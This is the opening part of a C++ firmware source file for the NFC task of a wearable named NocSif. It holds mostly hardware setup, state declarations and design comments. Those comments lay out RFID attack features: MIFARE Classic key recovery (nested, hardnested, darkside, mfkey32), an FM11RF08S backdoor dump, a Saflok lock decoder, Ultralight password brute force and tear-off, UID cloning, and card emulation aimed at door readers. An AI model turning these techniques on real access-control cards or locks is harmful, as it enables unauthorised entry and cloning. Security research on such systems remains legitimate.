/*
 * NocSif — NFC worker task implementation. See nfc.h.
 *
 * Built as C++ so it can call the vendored RFAL driver's classes directly; nfc.h exposes
 * a plain C API to the rest of the firmware.
 *
 * On first use: power the NFC rail, bring up SPI3 as a second device with manual chip
 * select, then run rfalNfcInitialize() to prove the chip is alive. A scan then calls
 * rfalNfcDiscover() and pumps the RFAL state machine until a tag activates or it times out.
 *
 * The ST25R3916 shares SPI3 with the microSD card, so the whole scan is done while
 * holding the SD lock to keep the two peripherals from interleaving on the bus.
 */
#include "nfc.h"

#include <stdio.h>
#include <string.h>
#include <strings.h>        /* strncasecmp — B1 ISO-DEP identity type-string match */
#include <sys/stat.h>       /* mkdir / stat — TL13 session-trace SD file */

#include "usb_gadget.h"     /* nocsif_usb_gadget_claim_sd — own /sd vs USB-MSC for the TL13 trace writer */

#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "driver/gpio.h"
#include "driver/spi_common.h"
#include "driver/spi_master.h"
#include "hal/spi_ll.h"             /* W5-E2b: bare-metal GPSPI3 register path for the FDT-critical loop */
#include "esp_log.h"
#include "esp_random.h"     /* esp_random — UL-C 3DES AUTHENTICATE RndA (T6, D5) */
#include "esp_rom_sys.h"    /* esp_rom_delay_us — UL tear-off field-cut timing (nfc_ul tear primitive) */

#include "power.h"          /* nocsif_power_nfc_rail */
#include "sdcard.h"         /* nocsif_sdcard_lock / _unlock (shared SPI3) */
#include "haptic.h"         /* #4 recovery feedback — card-detect + run-complete buzz          */
#include "audio.h"          /* #4 recovery feedback — audio cue (alert channel on no-haptic units) */
#include "reliability.h"    /* nocsif_reliability_safe_mode */
#include "wifi.h"           /* W5-Q: suspend Wi-Fi for a card-emulation session (snapshot + restore)      */
#include "ble.h"            /* W5-Q: hold the BLE background scan during a card-emulation session         */
#include "ltemode.h"        /* nocsif_ltemode_active: a boot without Wi-Fi and Bluetooth, short of internal RAM */
#include "lora.h"           /* W5-Q: pause SX1262 survey/listen/activity (shares SPI3) during emulation   */
#include "freertos/idf_additions.h" /* xTaskCreateWithCaps — PSRAM worker stack (RAM Phase A2) */
#include "esp_heap_caps.h"          /* MALLOC_CAP_SPIRAM */
#include "esp_memory_utils.h"       /* esp_ptr_external_ram — PSRAM-stack placement probe */
#include "esp_cpu.h"                /* esp_cpu_get_cycle_count: W5-E1 ns-resolution jitter clock */
#include "driver/gptimer.h"         /* W5-E1 hardware-timer alarm ISR for interrupt-dispatch jitter */
#include "esp_timer.h"              /* esp_timer_get_time— P2 response-latency instrumentation */
#include "esp_freertos_hooks.h"     /* idle hook: confirm IDLE1 really ran in the prio-19 emu yields */

/* Vendored C++ RFAL driver. */
#include "rfal_rfst25r3916.h"
#include "rfal_nfc.h"
#include "rfal_mf1.h"      /* T7: MIFARE Classic CRYPTO1 auth + block read (dictionary dump) */
#include "nocsif_iso14443a_rmt.h" /* W5-F: force the bare-metal READ-reply stream (sylvan door path) */
#include "mfkey32.h"       /* P3: on-watch mfkey32 sector-key solver */
#include "nfc_fm11rf08s.h" /* Fudan FM11RF08S / FM11RF08 backdoor dump + static-nested recovery */
#include "nfc_darkside.h"  /* TL16: darkside card-only key recovery (RF collection drives the solver) */
#include "nfc_hardnested_collect.h" /* TL5: hardnested nonce collection + Proxmark3 file serialization */
#include "keydict.h"       /* TL6: the active MIFARE Classic key dictionary (std/extended/custom) */
#include "saflok.h"        /* #4: Saflok/dormakaba MFC 1K basic-access decoder (UID->key, decrypt)  */
#include "nfc_store.h"     /* K2: per-record recovered-key blob (keys attach to the saved tag)   */
#include "ndef.h"          /* WR5/6/7/8/19: NDEF record serialisers (the compose UI builds; we write) */
#include "nfc_ul.h"        /* UL: MIFARE Ultralight / NTAG parallel path — detect + dump + PWD + tear-off */

#include "iclass_crypto.h" /* PC2/PC7: iCLASS key diversification + reader MAC + iClass CRC */

static const char *TAG = "nfc";

/* ---- hardware wiring (see docs/HARDWARE.md) -------------------------------------- */
#define NFC_SPI_HOST     SPI3_HOST
#define NFC_PIN_MOSI     34
#define NFC_PIN_MISO     33
#define NFC_PIN_SCK      35
#define NFC_PIN_CS       4        /* driven manually by RFAL, not by the SPI driver */
#define NFC_PIN_IRQ      5        /* active-high, polled rather than interrupt-driven */
#define NFC_PIN_LORA_CS  36       /* another device on the same bus; held high when idle */
#define NFC_SPI_HZ       5000000

#define NFC_DISCOVER_MS  2000U    /* how long each discovery poll cycle runs */
#define NFC_SCAN_TMO_MS  2600U    /* overall deadline for one scan attempt */
#define NFC_MAX_UID      10       /* longest NFC-A UID (triple NFCID1) */

/* ---- published state: worker writes one buffer, readers see the other (no locking) --- */
static char           s_status[2][16];
static char           s_readout[2][192];
static volatile int   s_status_i;
static volatile int   s_readout_i;

static void publish_status(const char *s)
{
    int n = s_status_i ^ 1;
    snprintf(s_status[n], sizeof s_status[n], "%s", s);
    s_status_i = n;
}
static void publish_readout(const char *s)
{
    int n = s_readout_i ^ 1;
    snprintf(s_readout[n], sizeof s_readout[n], "%s", s);
    s_readout_i = n;
}

/* ---- clone-grade read result (M6-P2 universal reader) ------------------------------
 * Double-buffered like the strings: the worker fills the back slot and flips the index
 * once the read is complete, so an LVGL getter always sees a consistent snapshot. */
static nocsif_nfc_info_t s_info[2];
static volatile int      s_info_i;

static nocsif_nfc_info_t *info_begin(void)   /* back slot, zeroed; the worker fills it */
{
    int n = s_info_i ^ 1;
    memset(&s_info[n], 0, sizeof s_info[n]);
    s_info[n].writable = -1;
    return &s_info[n];
}
static void info_commit(void) { s_info_i ^= 1; }   /* publish the back slot */

/* Raw memory image of the last read (T2T pages / NFC-V blocks). PSRAM, allocated lazily
 * at bring-up; the worker writes it during READING, the UI reads it only in DONE. */
static uint8_t        *s_dump;
static size_t          s_dump_cap;
static volatile size_t s_dump_len;

/* Read-flow state machine (nocsif_nfc_scan_state_t). */
static volatile int    s_scan_state;   /* NOCSIF_NFC_SCAN_* */
static volatile bool   s_scan_on;      /* UI wants the auto-detect loop running */
/* W4b card-present signal: set by the failure-path presence probe so the Read screen can tell
 * "something is in the field but I couldn't read it" (positioning / unsupported) apart from
 * "nothing there". -1 unknown, 0 nothing answered any HF tech, 1 a card answered a tech. */
static volatile int    s_card_present = -1;
static void set_scan_state(nocsif_nfc_scan_state_t s) { s_scan_state = (int)s; }

/* ---- module state ----------------------------------------------------------------- */
static SPIClass               s_spi;              /* Arduino-style SPI shim RFAL talks to */
static spi_device_handle_t    s_spi_dev;
static RfalRfST25R3916Class  *s_reader;
static RfalNfcClass          *s_nfc;
static RfalMf1Class          *s_mf1;               /* T7: MIFARE Classic dictionary dump */
static TaskHandle_t           s_task;
/* The worker's 6144 B stack lives in file-scope statics (internal BSS), NOT the heap. The old lazy
 * xTaskCreate asked the heap for a 6144-contiguous INTERNAL block (caps 0x804) on first NFC use;
 * once WiFi+BLE+LoRa+mic fragment the internal pool (largest seen ~1664 B) that alloc FAILS
 * ("failed to create nfc worker task") and NFC is dead until reboot — opening NFC early on a fresh
 * boot spawned fine, so the bug only bit in longer sessions. A BSS buffer is carved at link time —
 * before any radio runs, earlier and more reliably than a heap boot-reserve — so the worker always
 * spawns via xTaskCreateStatic regardless of heap state. The stack MUST stay internal (RFAL's
 * register ops + spi_master setup_priv_desc panic on a PSRAM stack, see gotcha-nfc-worker-spi-psram
 * -stack-panic / #305); BSS is internal RAM, so that invariant holds. StackType_t is uint8_t on the
 * Xtensa port, so NFC_TASK_STACK_SZ bytes == this many elements. Cost: ~6 KB of internal RAM held
 * for the session (as every other boot reserve is) — see docs/RAM-BUDGET.md. */
#define NFC_TASK_STACK_SZ 6144
static StackType_t            s_task_stack[NFC_TASK_STACK_SZ];
static StaticTask_t           s_task_tcb;
static bool                   s_brought_up;       /* rfalNfcInitialize succeeded */
static volatile bool          s_available;        /* mirror for the C getter */
static volatile bool          s_selftest_req;     /* next worker wake runs the HW self-test */
static volatile bool          s_aat_req;          /* next worker wake runs the AAT antenna sweep */
static volatile bool          s_nested_req;       /* next read runs the TL1 nested-attack feasibility probe */
static volatile bool          s_capture_req;      /* next wake runs the reader-auth capture (P1: emulate + log) */
static volatile bool          s_solve_req;        /* next wake runs the mfkey32 solver over s_cap's pairs (P3) */
static volatile bool          s_solve_selftest_req; /* next wake runs the mfkey32 known-answer self-test (P3)  */
static volatile bool          s_nested_recover_req; /* next read drives the on-watch nested recovery (TL3/TL4) */
static volatile bool          s_nested_selftest_req;/* next wake runs the nested solver known-answer self-test */
static volatile bool          s_darkside_selftest_req;/* next wake runs the darkside (TL16) known-answer self-test */
static volatile bool          s_emu_selftest_req;   /* next wake runs the W5-E2 responder cipher known-answer test */
static volatile bool          s_autopwn_req;      /* next read drives the TL18 autopwn orchestration (dict->nested) */
static volatile bool          s_darkside_rf_req;  /* next read fires TL16 darkside straight at the card (skip dict) */
static volatile bool          s_fm11_req;         /* next read drives the Fudan FM11RF08S backdoor dump + static-nested */
static volatile int           s_test_result;      /* nocsif_nfc_test_t verdict of the last self-test (PENDING=0) */
static volatile int           s_solve_state;      /* nocsif_nfc_solve_state_t (UI-polled) */
static volatile int           s_nested_state;     /* nocsif_nfc_nested_state_t (UI-polled) */
static nocsif_nfc_nested_t    s_nested;           /* nested-recovery result, polled by the Key Recovery screen */
static volatile int           s_autopwn_state;    /* nocsif_nfc_autopwn_state_t (UI-polled) */
static nocsif_nfc_autopwn_t   s_autopwn;          /* autopwn result, polled by the Key Recovery screen */
static nocsif_fm11_result_t   s_fm11_res;         /* last FM11RF08S / FM11RF08 run result (bridge-pollable) */
static const rfalNfcDevice   *s_fm11_cur_dev;     /* scope: set by classic_fm11_run for the RF shim calls */

/* TL5 — hardnested nonce collection (hardened cards; recovery runs off-watch). Params latched by the
 * request setter, consumed by the worker's classic_hardnested_collect(); the serialized Proxmark3 file
 * accumulates in s_hardnested (PSRAM), fetched over the bridge once the state reaches DONE. */
static volatile bool          s_hardnested_req;        /* next read drives hardnested collection             */
static volatile int           s_hardnested_state;      /* nocsif_nfc_hardnested_state_t (bridge-polled)      */
static volatile uint32_t      s_hardnested_collected;  /* nonces captured so far (live)                      */
static uint8_t                s_hn_anchor_block;       /* known-key block (the auth anchor)                  */
static uint8_t                s_hn_anchor_cmd;         /* RFAL_MF1_AUTH_KEY_A / _B for the anchor            */
static uint8_t                s_hn_anchor_key[RFAL_MF1_KEY_LEN];
static uint8_t                s_hn_trg_block;          /* target (hardened) block                            */
static uint8_t                s_hn_trg_cmd;            /* RFAL_MF1_AUTH_KEY_A / _B for the target            */
static uint32_t               s_hn_count;              /* requested nonce count                              */
static nocsif_hardnested_t    s_hardnested;            /* collector + serialized nonce file (PSRAM)          */

/* UID presented while emulating a MIFARE Classic for the reader-auth capture (mfkey32 P1). A fixed
 * default for now; a later increment lets the UI / bridge pick a saved tag's UID to impersonate. */
static uint8_t                s_cap_uid[4] = { 0xDE, 0xAD, 0xBE, 0xEF };

/* Tag nonce the emulator replies with after a reader's AUTH (mfkey32 P2). A FIXED value is correct:
 * mfkey32 recovers the key from two reader responses to the SAME nt (the reader supplies a fresh nr
 * each time), and mfkey32 works for any nt we pick (it just computes suc64(nt)). Kept constant so the
 * captured pairs share one nt. */
static const uint32_t         s_cap_nt = 0x01200145u;

/* W5-E4 nonce pre-fire gate. 0 = OFF (match the field-proven sylvan build, SYLVAN_PREFIRE_NONCE 0): the
 * cleartext first-auth nonce goes out via the PROVEN transceiveBits responder path (clean, auto parity).
 * The RXE bare-metal pre-fire carried into #396 is the 2026-12-14 version (be2f9e8) which LACKS the stale-
 * AUTH-IRQ read-to-clear that 16bafb9 later added on zen-bhabha (never merged into #396): without it the
 * fire mangles the nonce tail on the wire (PM3 trace: 0C A8 1D 4F -> 0C A8 5D 00!, parity errors), the
 * reader's CRYPTO1 never syncs, and AUTH fails even on a lenient reader. Re-enable ONLY once the fire site
 * at rfalRunListenModeWorker() carries that stale-IRQ-clear. See gotcha-nonce-fdt-stale-irq-clear. */
#define NOCSIF_EMU_PREFIRE_NONCE 0

/* W5-F/depth: emulated load-modulation depth = PT_MOD (reg 0x29) ptm_res[7:4]. Stock ships 5 (17.1x);
 * the field-proven sylvan door build pins 15 (max contrast). The coupling campaign showed ptm_res 11-15
 * is what crosses a strict reader's ENGAGE threshold where stock 5 drew zero response. Analog-only (no
 * data/timing path); re-pinned each listen arm because the listen (re)init resets PT_MOD. */
#define NOCSIF_EMU_PTM_RES 15

/* Capture-flow state + result, polled by the Capture Reader screen (nocsif_nfc_cap_state_t /
 * nocsif_nfc_capture_t). s_cap is written live by classic_reader_capture so the UI sees progress. */
static volatile int           s_cap_state;         /* nocsif_nfc_cap_state_t */
static nocsif_nfc_capture_t   s_cap;

/* ---- K2: recovered-key auto-fold -------------------------------------------------------------------
 * Keys recovered during a read-lock-held run (dictionary dump / nested / autopwn) are STAGED here on the
 * worker, then flushed ONCE after do_read() releases the shared SD/SPI lock — the keydict SD mirror and
 * the per-record blob must not re-enter that lock. The staging buffer lives in PSRAM (never the scarce
 * contiguous int-DMA pool), lazily allocated; 80 = the 4K worst case of a distinct A+B key per sector.
 * mfkey32 solve runs lock-free, so it stages + flushes inline. s_key_rec is the saved slot the UI has
 * bound the current work to (NO_ID = a fresh read not tied to a record); when set, each learned key is
 * also written onto that record's key blob so it reloads with the tag. */
#define NFC_LEARN_MAX 80
typedef struct { uint8_t sector; uint8_t slot; uint8_t key[6]; } nfc_learn_ent_t;
static nfc_learn_ent_t       *s_learn;              /* [NFC_LEARN_MAX] in PSRAM */
static int                    s_learn_n;
static volatile uint8_t       s_key_rec = NOCSIF_NFC_STORE_NO_ID;   /* record to attach keys to */
static nocsif_nfc_learned_t   s_learned;            /* last run's fold result (UI hook, polled) */

/* Stage one recovered key for the post-unlock flush (worker-local; no flash, no lock). sector may be
 * NOCSIF_NFC_KEY_SECTOR_ANY; slot is NOCSIF_NFC_KEY_SLOT_A/_B. Deduped against what is already staged. */
static void nfc_key_stage(uint8_t sector, uint8_t slot, const uint8_t key[6])
{
    if (!s_learn) {
        s_learn = (nfc_learn_ent_t *)heap_caps_calloc(NFC_LEARN_MAX, sizeof(nfc_learn_ent_t), MALLOC_CAP_SPIRAM);
        if (!s_learn) { ESP_LOGW(TAG, "key-stage: PSRAM alloc failed — keys not folded this run"); return; }
    }
    for (int i = 0; i < s_learn_n; i++) {
        if (s_learn[i].sector == sector && s_learn[i].slot == slot &&
            memcmp(s_learn[i].key, key, 6) == 0) return;      /* already staged */
    }
    if (s_learn_n >= NFC_LEARN_MAX) return;
    s_learn[s_learn_n].sector = sector;
    s_learn[s_learn_n].slot   = slot;
    memcpy(s_learn[s_learn_n].key, key, 6);
    s_learn_n++;
}

/* Fold every staged key into the active dictionary (future reads try them) and, when the work is bound to
 * a saved record, onto that record's key blob (reloads with the tag). Deduped + bounded in both stores.
 * Call OFF the shared SD/SPI lock. Records the "learned N new key(s)" tally for the UI (K1/E3) to show. */
static void nfc_keys_flush(void)
{
    if (!s_learn || s_learn_n == 0) return;    /* nothing recovered this run — keep the last tally */
    s_learned.total    = (uint8_t)(s_learn_n > 255 ? 255 : s_learn_n);
    s_learned.new_keys = 0;
    uint8_t rec = s_key_rec;
    for (int i = 0; i < s_learn_n; i++) {
        bool was_new = false;
        nocsif_keydict_learn(s_learn[i].key, &was_new);
        if (was_new && s_learned.new_keys < 255) s_learned.new_keys++;
        if (rec != NOCSIF_NFC_STORE_NO_ID) {
            nocsif_nfc_store_keys_add(rec, s_learn[i].sector, s_learn[i].slot, s_learn[i].key, NULL);
        }
    }
    nocsif_keydict_commit();                 /* one NVS + SD-mirror pass for the whole batch */
    s_learn_n = 0;
    if (s_learned.new_keys > 0) {
        ESP_LOGW(TAG, "keydict: learned %u new key(s) this run (%u folded)",
                 s_learned.new_keys, s_learned.total);
    }
}

/* #4 — recovery feedback. The owner wants a buzz when a card lands on the reader as a recovery run
 * begins, and a long buzz when the run finishes. The DRV2605 haptic is dead on some units (audio is
 * the alert channel there), so drive BOTH: the haptic effect (nocsif_haptic_play self-skips when the
 * chip is absent or the master Haptics gate is off) AND the matching audio cue (the reliable eyes-free
 * signal, gated only by the Sounds master). detect = CLICK + WAKE blip; done = the 750 ms ALERT buzz. */
static void nfc_recovery_feedback(bool done)
{
    nocsif_haptic_play(done ? NOCSIF_HAPTIC_ALERT : NOCSIF_HAPTIC_CLICK);
    nocsif_audio_cue(done ? NOCSIF_AUDIO_ALERT : NOCSIF_AUDIO_WAKE);
}

/* Set while classic_autopwn owns the run, so its internal nested phase doesn't fire a second
 * detect/complete cue — autopwn gives one detect at the start and one complete buzz at the end. */
static bool s_autopwn_active = false;
/* True once a standalone nested run has fired its card-detect cue, so the matching complete buzz only
 * fires for a run that actually started (never on a no-card / "run the dictionary first" early exit). */
static bool s_nested_detect_fired = false;

/* ---- Tag write engine (WR12/WR13/WR17) -------------------------------------------------
 * The UI stages one write (family + block span + bytes) via nocsif_nfc_write_blocks(), which
 * copies it here and notifies the worker; do_write() consumes s_write_req and fills s_wr. The
 * staged bytes live in internal BSS (small, <=512 B — within the static-RAM budget guard #314);
 * the worker reads them only after the notify, and the UI never re-stages until the result is
 * DONE/ERROR, so no locking is needed beyond the request flag. */
static volatile bool          s_write_req;         /* next worker wake runs do_write()        */
static nocsif_nfc_family_t    s_wr_family;         /* FAM_A (T2T) or FAM_V (NFC-V)            */
static uint8_t                s_wr_first;          /* first block/page number                */
static uint8_t                s_wr_n;              /* number of blocks/pages to write        */
static uint8_t                s_wr_bs;             /* bytes per block (4 for T2T)            */
static bool                   s_wr_verify;         /* WR17 read-back requested               */
static uint8_t                s_wr_data[NOCSIF_NFC_WR_MAX_BLOCKS * NOCSIF_NFC_WR_BLOCK_MAX];
static volatile int           s_wr_state;          /* nocsif_nfc_wr_state_t                   */
static nocsif_nfc_wr_result_t s_wr;                /* result, polled by the Write editor      */

/* ---- NDEF compose-write (WR5/6/7/8/19) --------------------------------------------------
 * nocsif_nfc_ndef_write() copies the UI's composed NDEF message into a lazily-allocated PSRAM
 * staging buffer (keeps internal BSS tiny — the static-RAM budget guard #314 is strict) and sets
 * s_ndef_req; do_ndef() wraps it for the target and writes it, publishing into the SAME s_wr
 * result the block-write engine uses, so the UI polls the existing write-state getters. The staged
 * bytes are read by the worker only after the notify, and the UI never re-stages until the result
 * is DONE/ERROR, so the request flag is the only synchronisation needed. */
static volatile bool          s_ndef_req;          /* next worker wake runs do_ndef()         */
static nocsif_nfc_family_t    s_ndef_family;       /* FAM_A / FAM_V / FAM_NONE (auto)         */
static bool                   s_ndef_verify;       /* WR17 read-back requested                */
static volatile uint16_t      s_ndef_len;          /* composed message length                 */
static uint8_t               *s_ndef_msg;          /* PSRAM staging buffer (NOCSIF_NDEF_MSG_MAX) */

/* ---- UL — MIFARE Ultralight / NTAG21x attacks (PWD_AUTH recovery + EEPROM tear-off) ----------
 * Same request idiom as the Classic attacks: a trigger sets a request flag + wakes the worker; the
 * flag is consumed in identify_and_read's Type-2 branch (do_read's one-shot path), which routes the
 * activated tag to nfc_ul via an ops vtable (ul_make_ops). Results are published to the double-free
 * snapshots below and polled by the UI / bridge. The staged parameters are tiny (BSS-cheap, #314). */
static volatile bool            s_ul_pwd_req;       /* next read runs the PWD_AUTH recovery            */
static volatile bool            s_ul_tear_req;      /* next read runs the tear-off                     */
static volatile bool            s_ul_cancel;        /* request a running brute / multi-cycle tear stop */
static volatile int             s_ul_pwd_state;     /* nocsif_nfc_ul_state_t (PWD, UI-polled)          */
static volatile int             s_ul_tear_state;    /* nocsif_nfc_ul_state_t (tear, UI-polled)         */
static nocsif_ul_pwd_result_t   s_ul_pwd;           /* PWD recovery result                             */
static nocsif_ul_tear_result_t  s_ul_tear;          /* tear-off result                                 */
static bool                     s_ul_pwd_brute;     /* staged: brute walk vs dictionary                */
static uint32_t                 s_ul_brute_start;   /* staged: first brute candidate                   */
static uint32_t                 s_ul_brute_count;   /* staged: brute candidate count (clamped)         */
static uint8_t                  s_ul_tear_page;     /* staged: tear target page                        */
static uint8_t                  s_ul_tear_data[4];  /* staged: bytes the torn WRITE carries            */
static uint32_t                 s_ul_tear_us;       /* staged: tear delay (us after the command)       */
static uint32_t                 s_ul_tear_cycles;   /* staged: tear cycles                             */
static int64_t                  s_ul_deadline_us;   /* wall-clock budget for the running attack (0=off)*/

/* ---- RD23 / WR9-WR11 — magic-tag detect + UID write / clone / wipe ----------------------
 * The probe and the write/clone/wipe ops run on the worker behind these flags (same request
 * pattern as the write engine). The write ops REUSE the write-engine result (s_wr / s_wr_state)
 * so the UI's write-result panel renders them unchanged; only the probe has its own state +
 * double-buffered result. The clone source image lives in a lazily-allocated PSRAM buffer, so the
 * BSS cost here stays tiny (within the #314 static-RAM budget guard). */
static volatile bool            s_magic_probe_req;  /* next worker wake runs do_magic_probe()      */
static volatile bool            s_magic_write_req;  /* next worker wake runs do_magic()            */
static volatile bool            s_magic_gen3_lock_req; /* next worker wake runs do_magic_gen3_lock() */
static volatile int             s_magic_state;      /* nocsif_nfc_magic_state_t (probe, UI-polled) */
static nocsif_nfc_magic_t       s_magic[2];         /* double-buffered probe result                */
static volatile int             s_magic_i;
static int                      s_magic_op;         /* nocsif_nfc_magic_op_t for the staged write  */
static nocsif_nfc_magic_class_t s_magic_cls;        /* class to drive (NONE = auto-detect)         */
static uint16_t                 s_magic_n;          /* blocks staged for the op (0 = whole card)   */
static bool                     s_magic_verify;
static uint8_t                 *s_magic_src;        /* PSRAM source image (block N at [N*16])       */
static size_t                   s_magic_src_cap;

static void magic_commit(void) { s_magic_i ^= 1; }  /* publish the back slot (lock-free double-buf) */

/* ---- Card emulation / listen-mode engine (EM2/EM3/EM4/EM7/EM8) ---------------------------
 * A continuous worker loop (emu_loop, like scan_loop / probe_loop) that arms NFC-A listen mode and
 * serves the staged tag to a reader. The UI stages the identity + image via nocsif_nfc_emulate_start
 * (copied here under no lock — the UI never re-stages while s_emu_on) and the worker fills s_emu live.
 * The image lives in a lazily-allocated PSRAM buffer (no BSS cost; the worker only READS it, and a
 * PSRAM data read — unlike a PSRAM stack or a flash op — is fine on this task). */
#define NFC_EMU_IMG_MAX   4096              /* NTAG21x (<=924 B), MIFARE Classic 1K (1024) / 4K (4096) */
static volatile bool          s_emu_on;            /* UI wants the emulation loop running           */
static volatile int           s_emu_state;         /* nocsif_nfc_emu_state_t (UI-polled)            */
static nocsif_nfc_emu_t       s_emu;               /* live snapshot, polled by the Emulating screen */
static nocsif_nfc_emu_t       s_emu_last;          /* W5-E3: latched at session end; survives re-arm + log churn for bridge readback */
static uint8_t                s_emu_uid[NOCSIF_NFC_UID_MAX];
static uint8_t                s_emu_uid_len;
static uint8_t                s_emu_atqa[2];
static uint8_t                s_emu_sak;
static int                    s_emu_mode;          /* nocsif_nfc_emu_mode_t, resolved at start      */
/* W5-F — Classic-emu {at} reply path: 1 = Flipper transparent-mode + RMT waveform (default), 0 = FIFO
 * fast reply. Toggled via the bridge ("nfc emuat rmt|fifo"); applied at each emu session start. */
static int                    s_emu_at_mode = 1;
static uint8_t               *s_emu_img;           /* PSRAM image the T2T/Classic modes READ from   */
static size_t                 s_emu_img_cap;
static volatile size_t        s_emu_img_len;
/* W5-E2: optional per-record CRYPTO1 key set (K2 blob) for Classic emulation. Lazily PSRAM-allocated
 * (no static-DRAM / coex cost); when absent the responder falls back to the dump's sector trailers. */
static nocsif_nfc_keys_t     *s_emu_keys;          /* PSRAM; NULL = resolve keys from dump trailers */
static bool                   s_emu_have_keys;     /* a key set was staged for this session         */

/* ---- W5-E1: interrupt-driven listen path + response-timing instrumentation ----------------
 * A real GPIO5 posedge ISR timestamps the ST25R3916 IRQ edge (field-on / RXE), so the listen
 * path reacts to a hardware event instead of only a poll cycle; the ISR does NO SPI (that would
 * re-trip gotcha-nfc-worker-spi-psram-stack-panic) — it only records the edge time + a count and
 * the worker does the register/FIFO work. A hardware-timer alarm ISR measures interrupt-dispatch
 * jitter at CPU-cycle resolution. See nfc.h nocsif_nfc_timing_t for what each number answers. */
static nocsif_nfc_timing_t    s_timing;            /* last measurement, polled by getter (LVGL-safe) */
static volatile int64_t       s_irq_edge_us;       /* esp_timer_get_time() at the last GPIO5 edge     */
static volatile uint32_t      s_irq_edge_count;    /* GPIO5 posedge firings this session (ISR-written) */
static bool                   s_irq_handler_added; /* our GPIO5 ISR handler is attached                */
static bool                   s_gpio_isr_svc_ours; /* we installed the shared GPIO ISR service          */
/* Dispatch-jitter accumulators: written ONLY by the alarm ISR, read after it is stopped. Raw CPU
 * cycles (converted to ns after, using the self-calibrated CPU MHz) so the ISR stays division-free. */
static volatile uint32_t      s_dj_prev_ccount;
static volatile uint32_t      s_dj_count;
static volatile uint32_t      s_dj_expected_cyc;   /* CPU cycles per alarm period (set before start)   */
static volatile uint32_t      s_dj_min_cyc;
static volatile uint32_t      s_dj_max_cyc;
static volatile uint64_t      s_dj_sum_cyc;

/* ---- MP: material / metal probe (eddy-current antenna-loading sensor) --------------------
 * A continuous worker loop (probe_loop, like scan_loop) that pulses the carrier under the SD
 * lock and reads Measure Amplitude / Measure Phase against a tared baseline. The snapshot is
 * double-buffered so an LVGL getter always sees a consistent cycle. Mutually exclusive with the
 * read / scan / capture paths (all share the field + bus); the UI starts it on screen entry and
 * stops it on exit, exactly like the Read screen's scan loop. */
static volatile bool          s_probe_on;          /* UI wants the live probe loop running */
static volatile bool          s_probe_tare_req;    /* (re)capture the away-from-metal baseline */
static volatile bool          s_probe_autozero = true; /* Probe Settings > Auto-zero (UI persists it; default on) */
static volatile int           s_probe_state;       /* nocsif_nfc_probe_state_t */
static nocsif_nfc_probe_t     s_probe[2];
static volatile int           s_probe_i;
/* The baseline lives here (not in the per-visit snapshot) so it survives leaving the screen: with
 * Auto-zero off, the next visit reuses it instead of re-zeroing. Amplitude/phase in 1/256 LSB (q8) so
 * the drift tracker's small per-cycle steps don't truncate away; noise floors in 1/16 LSB (q4). Worker-
 * owned; the API only reads s_pb_valid (a benign bool race). */
static volatile bool          s_pb_valid;
static int32_t                s_pb_amp_q8, s_pb_ph_q8;
static uint16_t               s_pb_na_q4,  s_pb_np_q4;
static uint8_t                s_pb_pp;     /* within-cycle ADC spread at the zero (0-1 = still ADC) */

/* Probe tuning — single-point, documented knobs the owner re-trims after calibration taps (MP8).
 * Amplitude/phase are the chip's raw 8-bit Measure registers (0..255). Readings are kept to 1/16 LSB
 * (q4) after averaging instead of being rounded back to a whole code — that, the noise-relative
 * detection bar, and folding the phase channel into the loading magnitude are the real sensitivity
 * levers (TX drive is already maxed at d_res=0, and the PR #311 `test aat` sweep showed the tuning
 * varactors move amplitude only ~2/255 on this board, so there is no frequency/tuning axis to add).
 * Range gain is modest regardless: reflected loading falls off ~d^-6. Defaults are first guesses, NOT a
 * calibrated instrument. */
#define PROBE_SAMPLES      32    /* amplitude + phase reads averaged per cycle (was 12, rounded to 1 LSB)   */
#define PROBE_SETTLE        2    /* reads discarded right after field-on (regulator / tank settling)        */
#define PROBE_TARE_CYCLES   8    /* cycles averaged into the baseline; their spread = the noise floor       */
#define PROBE_FS_LSB       48    /* combined loading (amplitude-equivalent LSB) that fills the dial         */
#define PROBE_PH_MRAD      12    /* Measure Phase step ~0.7 deg/LSB (datasheet-nominal; verify on samples)  */
#define PROBE_NOISE_MIN_Q4  4    /* per-channel floor minimum, dithering ADC (sub-code average is real)     */
#define PROBE_QUANT_MIN_Q4 10    /* ... rock-still ADC (pp <= 1): the mean moves in whole-code steps, so a
                                  * single drift step (16 q4) must stay under the 2x bar on either channel */
#define PROBE_DET_ON_X10   NOCSIF_NFC_PROBE_DET_X10 /* "detected" at >= 2.0x the measured noise floor ... */
#define PROBE_DET_OFF_X10  15    /* ... and released below 1.5x (hysteresis, no flicker at the bar)        */
#define PROBE_DET_HOLD      2    /* consecutive cycles over the bar before "detected" (no one-cycle blips) */
#define PROBE_CHAR_X10     30    /* loss-vs-detune character only called at >= 3x noise (angle too noisy)  */
#define PROBE_LOSS_TH      30    /* |loss lean| above this commits to lossy / low-loss                     */
#define PROBE_TRACK_X10    PROBE_DET_OFF_X10 /* auto-zero drift tracking only below the 1.5x release
                                  * level and while nothing is detected (soaks up one quantised drift step
                                  * on a still ADC; never follows a reading that is over the bar)          */
#define PROBE_TRACK_DIV    32    /* tracking IIR: baseline follows 1/32 of the residual per cycle (~2-4 s) */

/* Publish a filled snapshot: copy into the back slot, then flip the index (lock-free double-buffer,
 * same discipline as info_commit / the status strings). The worker fills a local struct and calls
 * this once per cycle so an LVGL getter never sees a half-written reading. */
static void probe_publish(const nocsif_nfc_probe_t *p) { s_probe[s_probe_i ^ 1] = *p; s_probe_i ^= 1; }

/* ---- TL12: antenna field-power diagnostic (carrier + current-draw gauge) -----------------
 * A continuous worker loop (antpwr_loop, same field-pulse-under-SD-lock shape as probe_loop) that
 * drives OUR OWN carrier and reads Measure Amplitude + the RF driver rail + the over-current bit, and
 * derives a field-power gauge + a current-draw / loading indication. Reader/antenna-health facing.
 * Double-buffered so an LVGL getter always sees a consistent cycle. */
static volatile bool          s_antpwr_on;         /* UI wants the field-power loop running */
static volatile int           s_antpwr_state;      /* nocsif_nfc_antpwr_state_t */
static nocsif_nfc_antpwr_t    s_antpwr[2];
static volatile int           s_antpwr_i;
static void antpwr_publish(const nocsif_nfc_antpwr_t *a) { s_antpwr[s_antpwr_i ^ 1] = *a; s_antpwr_i ^= 1; }

/* Field-power tuning (raw Measure Amplitude is 0..255; the RF rail is read in mV). Conservative
 * first guesses — a radiating antenna reads most of full-scale; owner may re-trim after bring-up. */
#define ANTPWR_SAMPLES    12     /* per-cycle amplitude/phase samples, averaged (coarse-ADC smoothing) */
#define ANTPWR_AMP_FS     0xE0   /* amplitude read as 100% field power (healthy carrier amplitude)     */
